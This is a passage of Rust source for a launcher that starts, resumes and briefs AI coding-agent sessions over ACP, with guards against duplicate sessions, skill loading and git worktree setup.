//! Launcher: turns "spawn an agent for X" into a worktree, a session row and
//! an ACP agent process.
//!
//! A launch is refused rather than duplicated. Every spawn asks first whether
//! the seat already has a live session: a wrong no puts two agents on one
//! piece of work, where a wrong yes costs a scheduler tick that asks again.

use std::path::{Path, PathBuf};
use std::sync::Arc;

use anyhow::{Context, Result, anyhow};

use ariadne_core::models::agent_of;
use ariadne_core::{GoalStatus, PromptKind, Seat, SessionStatus, SpecificationTool, TaskStatus};
use ariadne_store::{
    AgentPin, AgentSession, Explanation, Goal, MergeConflict, NewAgentEvent, NewExplanation,
    NewSession, PrOperationOwner, PullRequest, Repository, SessionFilter, Store, StoreError, Task,
    TaskAgent, TaskCleanup, TaskFilter,
};

use crate::acp::{AcpLaunch, AcpRuntime, Setup};
use crate::acp_discovery::AgentRegistry;
use crate::agents::{
    SpawnCtx, SpawnPlan, handoff_text, link_skills, plan_resume, plan_spawn, prompts,
};
use crate::attention;
use crate::branch::BranchWatchers;
use crate::config::Config;
use crate::gitwt::GitManager;

/// The named base of a task is not in its checkout, so its worktree has nothing
/// to start from.
#[derive(Debug, thiserror::Error)]
#[error("the base branch {base} does not exist in {repo_path}; make it again and retry")]
pub(crate) struct MissingBase {
    base: String,
    repo_path: String,
}

pub struct Launcher {
    pub cfg: Arc<Config>,
    pub forge_poll: std::sync::OnceLock<crate::forge::poll::ForgePoll>,
    pub store: Store,
    pub git: GitManager,
    /// The daemon-owned ACP agents: every session runs as a child process
    /// driven here.
    pub acp: AcpRuntime,
    /// The ACP agent registry: which executable a session's pin names, and
    /// what discovery measured about it.
    pub registry: AgentRegistry,
    /// The task branches whose head the daemon is following, so that a commit
    /// a column's agent makes reaches the clients watching its diff.
    pub branches: BranchWatchers,
    /// What the forge said of each request Ariadne works on, on its last
    /// read (pull-requests): held here, never stored.
    pub live: crate::forge::live::LivePulls,
    /// The tasks that can start and have no host yet (hosts).
    pub placements: crate::http::placer::Placements,
}

impl Launcher {
    /// The request row `id` keeps, as the forge read it last (pull-requests):
    /// an error until a fetch has read it, which the next fetch does.
    pub(crate) async fn pull_view(&self, id: &str) -> Result<PullRequest> {
        let row = self.store.get_pull_request(id).await?;
        crate::forge::live::of_row(&self.store, &self.live, row)
            .await?
            .with_context(|| format!("pull request {id} has not been read off the forge yet"))
    }

    fn run_dir(&self, session_id: &str) -> PathBuf {
        self.cfg.run_dir.join(session_id)
    }

    /// Refuse to double-spawn: one live session per (goal, task, seat), and
    /// per staffed agent where `agent_id` names one.
    ///
    /// This is the last guard before a second agent starts working on
    /// somebody else's task.
    async fn assert_no_live_session(
        &self,
        goal_id: Option<&str>,
        task_id: Option<&str>,
        seat: Seat,
        agent_id: Option<&str>,
    ) -> Result<()> {
        let live = self
            .store
            .list_sessions(SessionFilter {
                goal_id: goal_id.map(str::to_string),
                task_id: task_id.map(str::to_string),
                live_only: true,
                ..Default::default()
            })
            .await?;
        for s in live {
            if s.seat() == Some(seat)
                && agent_id.is_none_or(|a| Some(a) == s.task_agent_id.as_deref())
                && self.session_process_alive(&s).await
            {
                return Err(anyhow!(
                    "a live {} session already exists: {}",
                    seat.as_str(),
                    s.id
                ));
            }
        }
        Ok(())
    }

    /// Whether the agent process behind a session is alive: the runtime that
    /// owns the child answers ([`AcpRuntime::is_running`]), and it always
    /// answers.
    pub(crate) async fn session_process_alive(&self, session: &AgentSession) -> bool {
        self.acp.is_running(&session.id)
    }

    /// Assemble the adapter context for launching `session` in `cwd`.
    ///
    /// The agent's flags are read here rather than baked into the adapters, on
    /// every spawn and every resume alike: an edit to the agent config is meant
    /// to reach the next launch, whichever path that launch comes down.
    ///
    /// The model and the effort it runs at are the opposite: they are the ones
    /// the session was created with, off the pin its seat carries, and no
    /// launch of that session ever moves either. Editing a staffing is meant
    /// to steer the work defined after it, not to switch the model out from
    /// under a conversation already running.
    async fn spawn_ctx(
        &self,
        session: &AgentSession,
        cwd: PathBuf,
        initial_prompt: String,
    ) -> Result<SpawnCtx> {
        let skills = self.skills_of(session).await?;
        self.spawn_ctx_with(session, cwd, initial_prompt, skills)
            .await
    }

    /// What this agent knows, read here rather than passed in: one place
    /// decides what a session is briefed with, and the index in the prompt
    /// and the documents on disk are then the same list by construction.
    /// The orchestrator is staffed by nobody, so its one skill — the
    /// playbook — is named in code, and an edit to it reaches the next
    /// launch the way any task agent's skill does. A review session is
    /// staffed by the daemon, so its skill is named in code too
    /// (reviewing-a-request). A column's agent loads what it was staffed with,
    /// its column's skills where it was staffed with none. An explainer is
    /// staffed by nobody, and its skill is named in code as well
    /// (explanations).
    async fn skills_of(&self, session: &AgentSession) -> Result<Vec<ariadne_store::Skill>> {
        let seat = session.seat().context("a staffed session needs a seat")?;
        if seat == Seat::Explainer {
            let skill = ariadne_store::defaults::EXPLAINER_SKILL;
            return Ok(vec![self.store.get_skill(skill).await?]);
        }
        if let Some(pull_request_id) = &session.pull_request_id {
            // A review or a keeper staffed as an operation's agent loads
            // what that agent was staffed with: its column's skills and the
            // ones the user picked (reviewing-a-request,
            // babysitting-a-request-by-hand).
            if matches!(seat, Seat::Reviewer | Seat::Keeper)
                && let Some(agent_id) = &session.task_agent_id
            {
                return Ok(self.store.agent_skills(agent_id).await?);
            }
            let pull = self.pull_view(pull_request_id).await?;
            return match seat {
                Seat::Keeper => self.keeper_skills(&pull).await,
                _ => self.review_skills(&pull).await,
            };
        }
        Ok(match seat {
            // The agent of a fan-out step loads what it was staffed with, as
            // each other step agent does.
            Seat::Orchestrator if session.orchestrates_task() => match &session.task_agent_id {
                Some(id) => self.store.agent_skills(id).await?,
                None => Vec::new(),
            },
            Seat::Orchestrator => {
                let goal_id = session.goal_id.as_deref().context("no goal")?;
                let repository = self.store.get_goal_repository(goal_id).await?;
                let playbook = ariadne_store::defaults::ORCHESTRATION_SKILL;
                let added = ariadne_store::defaults::specification_tool_skill(
                    &[playbook.to_string()],
                    &repository.specification,
                );
                let mut skills = vec![self.store.get_skill(playbook).await?];
                if let Some(name) = added {
                    skills.push(self.store.get_skill(name).await?);
                }
                skills
            }
            Seat::Agent | Seat::Reviewer | Seat::Keeper | Seat::Explainer => {
                match &session.task_agent_id {
                    Some(id) => self.store.agent_skills(id).await?,
                    None => Vec::new(),
                }
            }
        })
    }

    /// What a review session loads (reviewing-a-request): `pr-reviewer`, its
    /// playbook, and the skills the user picked when asking, regardless of
    /// authorship. A skill deleted since is passed over rather than failing the
    /// launch.
    async fn review_skills(&self, pull: &PullRequest) -> Result<Vec<ariadne_store::Skill>> {
        let mut skills = vec![
            self.store
                .get_skill(ariadne_store::defaults::PR_REVIEWER_SKILL)
                .await?,
        ];
        for name in pull.review_skills() {
            if let Ok(skill) = self.store.get_skill(&name).await {
                skills.push(skill);
            }
        }
        Ok(skills)
    }

    /// What a keeper session loads (babysitting-a-request-by-hand):
    /// `pr-babysit`, the same playbook the landing step of a task loads
    /// (workflows), and the skills the user picked when asking. A skill deleted
    /// since is passed over rather than failing the launch.
    async fn keeper_skills(&self, pull: &PullRequest) -> Result<Vec<ariadne_store::Skill>> {
        let mut skills = vec![
            self.store
                .get_skill(ariadne_store::defaults::PR_BABYSIT_SKILL)
                .await?,
        ];
        for name in pull.babysit_skills() {
            if let Ok(skill) = self.store.get_skill(&name).await {
                skills.push(skill);
            }
        }
        Ok(skills)
    }

    /// [`Self::spawn_ctx`] with the skills already decided.
    /// Whether the requester of `session` is the user: its task has no parent
    /// and no goal, so it has no orchestrator
    /// (prompts-and-simplified-technical-english, "Requester by the parent of
    /// a task").
    async fn user_is_requester(&self, session: &AgentSession) -> Result<bool> {
        let Some(task_id) = &session.task_id else {
            return Ok(false);
        };
        let task = self.store.get_task(task_id).await?;
        Ok(task.goal_id.is_none() && !self.store.is_subtask(&task).await?)
    }

    async fn spawn_ctx_with(
        &self,
        session: &AgentSession,
        cwd: PathBuf,
        initial_prompt: String,
        skills: Vec<ariadne_store::Skill>,
    ) -> Result<SpawnCtx> {
        let extra_flags = self.store.agent_flags(agent_of(&session.model)).await?;
        let seat = session.seat().context("a staffed session needs a seat")?;
        let run_dir = self.run_dir(&session.id);
        // Linked before the adapter plans anything, and by the same call that
        // renders the index, so what the prompt names resolves through it.
        // Linked on every launch, staffed with a skill or not: the agent can
        // still open any skill the link carries, and a resume never keeps a
        // stale link behind an empty staffing.
        let skills_dir = link_skills(&run_dir, &self.cfg.skills_dir)?;
        // The agent of a step has the texts of its seat: the agent's, or the
        // orchestrator's for the agent of a fan-out step (planning-a-goal,
        // "Agents of the specification workflow"). Its requester is a fact
        // of its task.
        let step_agent = session.pull_request_id.is_none() && session.is_step_agent();
        let user_requester = step_agent && self.user_is_requester(session).await?;
        let system_prompt = match session.pull_request_id {
            Some(_) => prompts::pull_request_system_prompt(seat, &skills, Some(&skills_dir)),
            None if step_agent => {
                prompts::step_system_prompt(seat, user_requester, &skills, Some(&skills_dir))
            }
            None => prompts::system_prompt(seat, &skills, Some(&skills_dir)),
        };
        let skill_index = prompts::skill_index(&skills, Some(&skills_dir));
        let skill_supplements = match session.pull_request_id {
            Some(_) => prompts::skill_supplements(prompts::pull_request_seat(seat), &skills),
            None if step_agent => prompts::step_skill_supplements(seat, &skills),
            None => prompts::skill_supplements(seat, &skills),
        };
        let tool_env = SpecificationTool::ALL
            .into_iter()
            .filter(|tool| skills.iter().any(|skill| skill.name == tool.as_str()))
            .flat_map(|tool| tool.env())
            .map(|(name, value)| (name.to_string(), value.to_string()))
            .collect();
        if session.goal_id.is_none()
            && session.pull_request_id.is_none()
            && session.task_id.is_none()
        {
            anyhow::bail!("a staffed session needs a goal, task, or pull request");
        }
        // The orchestrator plans in its agent's plan mode while its goal is
        // in planning (acp-runtime, "Launches with plan mode"). No other seat
        // changes mode.
        let plan_mode = match (&session.goal_id, &session.pull_request_id) {
            (Some(goal_id), None) if seat == Seat::Orchestrator => {
                self.store.get_goal(goal_id).await?.status() == GoalStatus::Planning
            }
            _ => false,
        };
        let explanation_id = match seat {
            Seat::Explainer => self
                .store
                .explanation_of_session(&session.id)
                .await?
                .map(|explanation| explanation.id),
            _ => None,
        };
        // The pin is `<agent>:<model>`; the agent is told only its own half.
        let model = session
            .model
            .split_once(':')
            .map_or(session.model.as_str(), |(_, model)| model)
            .to_string();
        Ok(SpawnCtx {
            session_id: session.id.clone(),
            // Minted here, once per launch: the row is told it in
            // [`Self::launch`], before the agent it belongs to exists.
            launch_id: ariadne_core::id::new_id(),
            goal_id: session.goal_id.clone(),
            task_id: session.task_id.clone(),
            pull_request_id: session.pull_request_id.clone(),
            explanation_id,
            seat,
            run_dir,
            cwd,
            socket_path: self.cfg.socket_path.clone(),
            cli_bin: self.cfg.cli_bin.clone(),
            system_prompt,
            skill_index,
            skill_supplements,
            user_requester,
            tool_env,
            skills_dir: Some(skills_dir),
            initial_prompt,
            model,
            effort: session.effort.clone(),
            extra_flags,
            plan_mode,
        })
    }

    /// Shared launch tail for fresh spawns and resumes: persist the internal
    /// session id, and start the agent the session's pin names as the
    /// daemon's own child, driven over the protocol (`crate::acp`).
    ///
    /// What runs is the installed or configured command of the agent the pin's first
    /// segment names, with the agent's configured flags behind it; a pin
    /// naming no registry agent fails the launch. A resume is gated on what
    /// discovery measured about that agent first.
    ///
    /// `launch_id` is what this run of the agent will report under, and the
    /// row is given it before the process starts. Both halves of that order
    /// matter on a relaunch, where one process is being torn down as another
    /// starts under the same session id: written any later, the new agent's
    /// first events would name a launch the row had not heard of; written any
    /// earlier, the old agent's last ones would still count.
    async fn launch(&self, session: &AgentSession, plan: SpawnPlan, launch_id: &str) -> Result<()> {
        let _admission = self.cfg.portable.admission.read().await;
        anyhow::ensure!(
            self.cfg.portable.allows_session(session),
            "worker maintenance blocks new work"
        );
        if let Some(internal) = &plan.internal_session_id {
            self.store
                .set_session_internal_id(&session.id, internal)
                .await?;
        }
        // The repository the session works in answers its permission
        // requests, and holds what `learn` remembers. A learned key names its
        // checkout and the session's branch by placeholders: the task's
        // branch for a column's agent, the request's head for a review
        // session.
        let mut task_branch = None;
        let repository = match &session.task_id {
            Some(task_id) => {
                let task = self.store.get_task(task_id).await?;
                // A task from a goal has no branch to name.
                task_branch = Some(task.branch.clone()).filter(|branch| !branch.is_empty());
                Some(self.store.get_repository(&task.repo_id).await?)
            }
            // A pull request session works in its request's repository, on
            // the request's head branch (pull-requests).
            None if session.pull_request_id.is_some() => {
                let pull = self
                    .pull_view(session.pull_request_id.as_deref().unwrap_or_default())
                    .await?;
                task_branch = Some(pull.head_branch.clone());
                Some(self.store.get_repository(&pull.repository_id).await?)
            }
            None if session.goal_id.is_some() => Some(
                self.store
                    .get_goal_repository(session.goal_id.as_deref().context("session has no goal")?)
                    .await?,
            ),
            None => anyhow::bail!("session has no repository"),
        }
        .context("session has no repository")?;
        let permission_mode = repository.permission_mode();
        let repository_id = repository.id;
        let repository_path = repository.path;
        self.acp.set_task_branch(&session.id, task_branch);
        let agent_id = agent_of(&session.model);
        let launched = self
            .registry
            .launch_program(agent_id, &session.id)
            .await
            .with_context(|| format!("session {} is pinned to `{}`", session.id, session.model))?;
        let gateway = self
            .registry
            .gateway_launch(&session.model)
            .await
            .with_context(|| format!("session {} is pinned to `{}`", session.id, session.model))?;
        if plan.config.resume_session_id.is_some() {
            self.assert_acp_session_resumable(session, agent_id).await?;
        }
        let mut command = launched.command.into_iter();
        let program = command.next().context("the registry command is empty")?;
        let args = command.chain(plan.args).collect();
        self.store
            .set_session_launch(&session.id, launch_id)
            .await?;
        self.acp
            .launch(AcpLaunch {
                session_id: session.id.clone(),
                launch_id: launch_id.to_string(),
                program,
                agent_id: agent_id.to_string(),
                args,
                agent_env: launched.env.clone(),
                // What Ariadne sets comes last, over the same name.
                env: launched.env.into_iter().chain(plan.env).collect(),
                cwd: plan.cwd,
                config: plan.config,
                repository_id,
                repository_path,
                permission_mode,
                default_mode: crate::acp::starts_in_default_mode(agent_id),
                gateway,
                orchestrated_goal: match (session.seat(), &session.pull_request_id) {
                    (Some(Seat::Orchestrator), None) => session.goal_id.clone(),
                    _ => None,
                },
            })
            .await
            .context("spawning the ACP agent")?;
        // What the next start is paced from (scheduler-attention-and-watchdogs,
        // "Starts that are paced").
        if crate::scheduler::is_paced(session) {
            self.cfg.load.agent_started(tokio::time::Instant::now());
        }
        // Stamped before the status, so that a session seen `running` is
        // always a session whose launch is dated: the scheduler measures a
        // resumed agent's silence from here, and a launch it cannot date is a
        // launch it cannot watch.
        self.store.mark_session_launched(&session.id).await?;
        // Running, but only over a row still starting: the driver reports
        // from the moment it spawns, and an agent that failed fast has ended
        // the row by now — Running written over that would resurrect it until
        // the sweep retires it again.
        if self.store.get_session(&session.id).await?.status() == SessionStatus::Starting {
            self.store
                .set_session_status(&session.id, SessionStatus::Running)
                .await?;
        }
        Ok(())
    }

    /// Refuse to resume a session of an agent that cannot load one.
    ///
    /// Discovery measures whether an agent supports `session/load`
    /// (`session_load`), and an agent without it has no way back into a
    /// stored conversation: a launch that went ahead would open a fresh
    /// session and call it the old one. The refusal names the session and
    /// the agent, which is what the caller reports.
    async fn assert_acp_session_resumable(
        &self,
        session: &AgentSession,
        agent_id: &str,
    ) -> Result<()> {
        let resumable = self
            .registry
            .capabilities_of(agent_id)
            .await
            .is_some_and(|capabilities| capabilities.session_load);
        if !resumable {
            anyhow::bail!(
                "session {} is not resumable: ACP agent {agent_id} does not support session/load",
                session.id
            );
        }
        Ok(())
    }

    async fn spawn(
        &self,
        session: &AgentSession,
        cwd: PathBuf,
        initial_prompt: String,
    ) -> Result<()> {
        let ctx = self.spawn_ctx(session, cwd, initial_prompt).await?;
        let plan = plan_spawn(&ctx)?;
        self.launch(session, plan, &ctx.launch_id).await?;
        self.clear_superseded_attention(session).await;
        Ok(())
    }

    /// The session of one staffed agent on this task there is something to
    /// resume, and the agent conversation it left behind: the most recent one
    /// with a conversation in it ([`Self::has_conversation`]).
    ///
    /// A session that never got going has none, and that is nothing to resume
    /// — the caller spawns afresh instead.
    async fn resumable_session(
        &self,
        task_id: &str,
        agent_id: &str,
    ) -> Result<Option<(AgentSession, String)>> {
        let sessions = self
            .store
            .list_sessions(SessionFilter {
                task_id: Some(task_id.to_string()),
                ..Default::default()
            })
            .await?;
        for s in sessions.into_iter().rev() {
            if s.is_step_agent()
                && s.task_agent_id.as_deref() == Some(agent_id)
                && let Some(internal) = self.has_conversation(&s).await?
            {
                return Ok(Some((s, internal)));
            }
        }
        Ok(None)
    }

    /// The agent conversation a resume of `session` reopens: its captured
    /// internal id, where its agent is still up or a prompt ever went out on
    /// it.
    ///
    /// An agent names its conversation at `session/new`, but one that dies
    /// before its first turn — a model pin refused while it is rate limited —
    /// may have saved nothing under that name, and claude-acp does not. A
    /// resume of it fails on "Resource not found", and the briefing it
    /// carried is lost, while the conversation that holds the work is an
    /// older session of the same seat.
    async fn has_conversation(&self, session: &AgentSession) -> Result<Option<String>> {
        let Some(internal) = session.internal_session_id.clone() else {
            return Ok(None);
        };
        if session.status().is_live() {
            return Ok(Some(internal));
        }
        let prompted = self
            .store
            .count_session_events(&session.id, "user_prompt_submit")
            .await?
            > 0;
        Ok(prompted.then_some(internal))
    }

    /// The tail every resume shares, once the row has been put back on its
    /// feet: the agent launched again in `cwd`, on the conversation `internal`
    /// names, with `instruction` to come back to.
    async fn launch_resumed(
        &self,
        session: &AgentSession,
        cwd: PathBuf,
        internal: &str,
        instruction: &str,
    ) -> Result<AgentSession> {
        let ctx = self.spawn_ctx(session, cwd, String::new()).await?;
        let plan = plan_resume(&ctx, internal, instruction)?;
        self.launch(session, plan, &ctx.launch_id).await?;
        self.store
            .get_session(&session.id)
            .await
            .map_err(Into::into)
    }

    /// Drop the attention carried by the sessions this fresh one replaces.
    ///
    /// A session that ended needing the user keeps saying so until something
    /// is done about it, and starting its replacement is that something — but
    /// only once the replacement is actually up: a spawn that dies on the way
    /// leaves the old row flagged, which is what the flag is for. Resumes take
    /// the other road (`restart_session` clears the row it relaunches); this
    /// is for the fresh spawn that supersedes a row instead of reviving it.
    ///
    /// "Replaces" is the identity a spawn is refused for: the seat on this
    /// goal and task, and for a column's agent the staffed agent too, since
    /// the agents of a task's columns are siblings that only their agent row
    /// tells apart.
    async fn clear_superseded_attention(&self, session: &AgentSession) {
        let Ok(siblings) = self
            .store
            .list_sessions(SessionFilter {
                goal_id: session.goal_id.clone(),
                task_id: session.task_id.clone(),
                ..Default::default()
            })
            .await
        else {
            return;
        };
        for previous in siblings {
            if previous.id != session.id
                && previous.task_id == session.task_id
                && previous.pull_request_id == session.pull_request_id
                && previous.seat() == session.seat()
                && (!previous.is_step_agent() || previous.task_agent_id == session.task_agent_id)
                && previous.attention_reason().is_some()
            {
                tracing::info!(
                    session = %previous.id,
                    replacement = %session.id,
                    "superseded by a fresh session, clearing its attention"
                );
                let _ = self.store.clear_session_attention(&previous.id).await;
            }
        }
    }

    /// The briefing an orchestrator starts on, for a spawn and a switch
    /// alike: the goal, its workflow with every column, and its repository.
    async fn orchestrator_briefing(
        &self,
        goal: &ariadne_store::Goal,
        repo: &Repository,
    ) -> Result<String> {
        let template = prompts::template_for(PromptKind::OrchestratorBriefing);
        let steps = self.store.goal_steps(&goal.id).await?;
        Ok(prompts::orchestrator_briefing(template, goal, repo, &steps))
    }

    /// Spawn the orchestrator in the goal's repository checkout.
    pub async fn spawn_orchestrator(&self, goal_id: &str) -> Result<AgentSession> {
        let goal = self.store.get_goal(goal_id).await?;
        let repo = self.store.get_repository(&goal.repository_id).await?;
        self.assert_no_live_session(Some(goal_id), None, Seat::Orchestrator, None)
            .await?;

        let session = self
            .store
            .create_session(NewSession {
                goal_id: Some(goal.id.clone()),
                task_id: None,
                seat: Some(Seat::Orchestrator),
                task_agent_id: None,
                model: goal.model.clone(),
                effort: goal.effort.clone(),
                worktree_path: None,
                pull_request_id: None,
            })
            .await?;

        let briefing = self.orchestrator_briefing(&goal, &repo).await?;
        self.spawn(&session, PathBuf::from(&repo.path), briefing)
            .await?;
        self.store
            .get_session(&session.id)
            .await
            .map_err(Into::into)
    }

    /// Resume the goal's orchestrator in place — the same row, on the
    /// conversation it left behind — or spawn a first one where there is
    /// nothing to resume.
    ///
    /// One orchestrator per goal, for the whole goal: it holds the plan and
    /// what the user agreed with it. An agent process that went away — a
    /// daemon restart takes every one down — is that same orchestrator put
    /// back on its feet, not a stranger starting from the briefing.
    pub(crate) async fn resume_orchestrator(
        &self,
        goal_id: &str,
        instruction: &str,
    ) -> Result<AgentSession> {
        let repo = self.store.get_goal_repository(goal_id).await?;
        let sessions = self
            .store
            .list_sessions(SessionFilter {
                goal_id: Some(goal_id.to_string()),
                ..Default::default()
            })
            .await?;
        let mut found = None;
        for s in sessions.into_iter().rev() {
            if s.seat() == Some(Seat::Orchestrator)
                && let Some(internal) = self.has_conversation(&s).await?
            {
                found = Some((s, internal));
                break;
            }
        }
        let Some((previous, internal)) = found else {
            return self.spawn_orchestrator(goal_id).await;
        };
        self.assert_no_live_session(Some(goal_id), None, Seat::Orchestrator, None)
            .await?;
        let session = self.store.restart_session(&previous.id, None).await?;
        self.launch_resumed(&session, PathBuf::from(&repo.path), &internal, instruction)
            .await
    }

    /// Launch one workflow agent on the task's shared branch and worktree:
    /// its earlier conversation resumed where it left one on the pin the
    /// agent still has, a fresh one where it did not, where the last launch
    /// died on arrival, or where a staffing edit moved the agent's model or
    /// effort since — a session freezes its pin at its first launch
    /// (models-effort-and-pins), so the new pin gets a session of its own and
    /// the old one stays as history. The scheduler supplies the durable column
    /// prompt after this launch.
    pub async fn start_step_agent(&self, task: &Task, agent: &TaskAgent) -> Result<AgentSession> {
        // The agent of a fan-out step has the orchestrator seat, and each
        // other step agent the agent seat (workflows, "Subflow of a fan-out
        // step").
        let steps = self.store.task_steps(task).await?;
        let seat = match ariadne_store::works_fan_out(&steps, &agent.step) {
            true => Seat::Orchestrator,
            false => Seat::Agent,
        };
        self.assert_no_live_session(
            task.goal_id.as_deref(),
            Some(&task.id),
            seat,
            Some(&agent.id),
        )
        .await?;
        let (cwd, worktree) = self
            .agent_place(task, task.worktree_path.as_deref().map(PathBuf::from))
            .await?;
        let previous = self.resumable_session(&task.id, &agent.id).await?;
        let (session, internal) = match previous {
            Some((previous, internal))
                if !previous.died_on_arrival()
                    && previous.model == agent.model
                    && previous.effort == agent.effort =>
            {
                (
                    self.store
                        .restart_session(&previous.id, worktree.as_deref())
                        .await?,
                    Some(internal),
                )
            }
            _ => (
                self.store
                    .create_session(NewSession {
                        goal_id: task.goal_id.clone(),
                        task_id: Some(task.id.clone()),
                        seat: Some(seat),
                        task_agent_id: Some(agent.id.clone()),
                        model: agent.model.clone(),
                        effort: agent.effort.clone(),
                        worktree_path: worktree,
                        pull_request_id: None,
                    })
                    .await?,
                None,
            ),
        };
        let ctx = self.spawn_ctx(&session, cwd, String::new()).await?;
        let mut plan = match internal {
            Some(internal) => plan_resume(&ctx, &internal, "")?,
            None => plan_spawn(&ctx)?,
        };
        plan.config.initial_prompt = None;
        self.launch(&session, plan, &ctx.launch_id).await?;
        self.clear_superseded_attention(&session).await;
        Ok(self.store.get_session(&session.id).await?)
    }

    /// The first briefing of a column: the task, the column, the values its
    /// commands act on, and what the column before it said.
    pub async fn step_first_briefing(
        &self,
        task: &Task,
        step: &ariadne_store::GoalStep,
        previous: &str,
    ) -> Result<String> {
        let task = self.store.get_task(&task.id).await?;
        let repo = self.briefed_repository(&task).await?;
        let briefing = prompts::step_briefing(
            prompts::template_for(PromptKind::StepBriefing),
            &task,
            &repo,
            &self.store.task_base_branch(&task).await?,
            step,
            previous,
        );
        let briefing = match &task.issue_url {
            Some(url) if self.is_first_agent(&task, step).await? => {
                format!(
                    "{briefing}\n\n{}",
                    prompts::issue_briefing(url, task.landing())
                )
            }
            _ => briefing,
        };
        // The agent of a fan-out step staffs each subtask on the steps of the
        // subflow, so its briefing names them (planning-a-goal, "Content of
        // the orchestrator briefing").
        let Some(subflow) = &step.subflow else {
            return Ok(briefing);
        };
        let workflow = self
            .store
            .task_workflow(&task.id)
            .await?
            .unwrap_or_default();
        Ok(format!(
            "{briefing}\n\n{}",
            prompts::subflow_briefing(&workflow, step, subflow)
        ))
    }

    /// Whether `step` is the work of the first agent of `task`.
    async fn is_first_agent(&self, task: &Task, step: &ariadne_store::GoalStep) -> Result<bool> {
        let steps = self.store.task_steps(task).await?;
        Ok(ariadne_store::agent_parts(&steps)
            .next()
            .is_some_and(|first| first.id == step.id))
    }

    /// The repository of `task` as a briefing names it. The `Repo:` line of a
    /// subtask is the checkout that holds its base branch: the worktree of
    /// its parent, where the parent has one, and else the primary checkout
    /// (prompts-and-simplified-technical-english, "Repo line of a subtask
    /// briefing").
    async fn briefed_repository(&self, task: &Task) -> Result<Repository> {
        let mut repo = self.store.get_repository(&task.repo_id).await?;
        if let Some(parent) = self.store.parent_of(task).await?
            && let Some(worktree) = parent.worktree_path
            && Path::new(&worktree).is_dir()
        {
            repo.path = worktree;
        }
        Ok(repo)
    }

    /// The briefing of the column's entry that `transitions` ends on, and
    /// whether it is the full briefing.
    ///
    /// A first entry is the first briefing, with the report that brought the
    /// task in as `Previous:`. A later entry is the return: what sent the
    /// task to the column and its reason, whole. A `fresh` conversation on a
    /// later entry has read nothing, so it is briefed on the task first, with
    /// the report of the column before as `Previous:`, and told the return.
    /// Each one ends with the merge conflicts that the column has open
    /// (workflows, "Conflict in the briefing of a column").
    pub(crate) async fn column_entry_briefing(
        &self,
        task: &Task,
        steps: &[ariadne_store::GoalStep],
        StepWork { step, part }: StepWork<'_>,
        transitions: &[ariadne_store::TaskTransition],
        fresh: bool,
    ) -> Result<(String, bool)> {
        let (mut briefing, full) = self
            .entry_briefing(task, steps, StepWork { step, part }, transitions, fresh)
            .await?;
        if let Some(conflicts) = self.open_merge_conflicts(task, step).await? {
            briefing.push_str("\n\n");
            briefing.push_str(&conflicts);
        }
        Ok((briefing, full))
    }

    /// [`Self::column_entry_briefing`] without the merge conflicts.
    async fn entry_briefing(
        &self,
        task: &Task,
        steps: &[ariadne_store::GoalStep],
        StepWork { step, part }: StepWork<'_>,
        transitions: &[ariadne_store::TaskTransition],
        fresh: bool,
    ) -> Result<(String, bool)> {
        let Some((entry, before)) = transitions.split_last() else {
            return Ok((self.step_first_briefing(task, part, "").await?, true));
        };
        let seen = before.iter().any(|t| t.enters(&step.id));
        let retry = entry.from_status == "ready"
            && transitions
                .iter()
                .any(|t| t.from_status == "failed" && t.to_status == "ready");
        let reason = entry
            .reason
            .as_deref()
            .or_else(|| {
                if retry {
                    transitions
                        .iter()
                        .rev()
                        .find(|t| t.to_status == "failed")
                        .and_then(|t| t.reason.as_deref())
                } else {
                    None
                }
            })
            .unwrap_or("");
        if !seen {
            return Ok((self.step_first_briefing(task, part, reason).await?, true));
        }
        let direction = if retry {
            "retry"
        } else if entry.from_step.as_ref().is_some_and(|id| {
            // The user can send a step back to itself.
            steps
                .iter()
                .any(|s| &s.id == id && s.ordinal >= step.ordinal)
        }) {
            "back"
        } else {
            "forward"
        };
        let ret = prompts::step_return(
            prompts::template_for(PromptKind::StepReturn),
            task,
            part,
            direction,
            reason,
        );
        if !fresh {
            return Ok((ret, false));
        }
        // The return reason is in the return part only.
        let previous = previous_report(transitions, steps, step);
        let first = self.step_first_briefing(task, part, previous).await?;
        Ok((format!("{first}\n\n{ret}"), true))
    }

    /// The first briefing of a task with no workflow: the task and the two
    /// calls that end it.
    pub async fn task_first_briefing(&self, task: &Task) -> Result<String> {
        let task = self.store.get_task(&task.id).await?;
        let repo = self.briefed_repository(&task).await?;
        let base = self.store.task_base_branch(&task).await?;
        Ok(prompts::task_briefing(&task, &repo, &base))
    }

    /// Legacy linked goals and all worker drafts use the fetched base.
    pub(crate) async fn uses_worker_base(
        &self,
        task: &Task,
        goal: &Goal,
    ) -> Result<bool, StoreError> {
        Ok(goal.origin_goal_id.is_some()
            || task.origin_task_id.is_some()
            || self.store.remote_task_context(&task.id).await?.is_some())
    }

    /// Where an agent of `task` works, and the worktree that its session
    /// records. That is the worktree of the task, and for a task that the
    /// upgrade made from a goal the primary checkout, which no session records:
    /// the cleanup of a task removes each worktree of its sessions
    /// (repositories-branches-and-worktrees, "Place of the agent of a task from
    /// a goal").
    async fn agent_place(
        &self,
        task: &Task,
        keep: Option<PathBuf>,
    ) -> Result<(PathBuf, Option<String>)> {
        let repo = self.store.get_repository(&task.repo_id).await?;
        if task.branch.is_empty() {
            return Ok((PathBuf::from(repo.path), None));
        }
        let worktree = Box::pin(self.task_worktree(task, &repo, keep)).await?;
        let recorded = worktree.display().to_string();
        Ok((worktree, Some(recorded)))
    }

    /// The task's one worktree, checked out on its branch: created on the
    /// first column's first launch, and created again whenever it has been
    /// cleaned up under a task that is still going. Every column works in it
    /// in turn — the branch is the task's from the first commit to the last
    /// column.
    ///
    /// `keep` is the tree the task was working in — kept while it is still on
    /// disk, since an agent is put back where the task left off rather than
    /// beside it. A first spawn passes `None` and gets the canonical path.
    async fn task_worktree(
        &self,
        task: &Task,
        repo: &Repository,
        keep: Option<PathBuf>,
    ) -> Result<PathBuf> {
        let worktree = match keep {
            Some(existing) if existing.is_dir() => existing,
            _ => self
                .cfg
                .worktree_root
                .join(task.goal_id.as_deref().map(tail).unwrap_or("tasks"))
                .join(format!("{}-eng", tail(&task.id))),
        };
        // A task that moved here starts its branch afresh, once (hosts): the
        // tree and the branch of an earlier run on this host go first.
        let fresh = self
            .store
            .task_move(&task.id)
            .await?
            .is_some_and(|moved| moved.fresh_branch != 0);
        if fresh {
            let repo_path = Path::new(&repo.path);
            if worktree.exists() {
                self.git.remove_worktree(repo_path, &worktree).await?;
            }
            self.git.prune_worktrees(repo_path).await?;
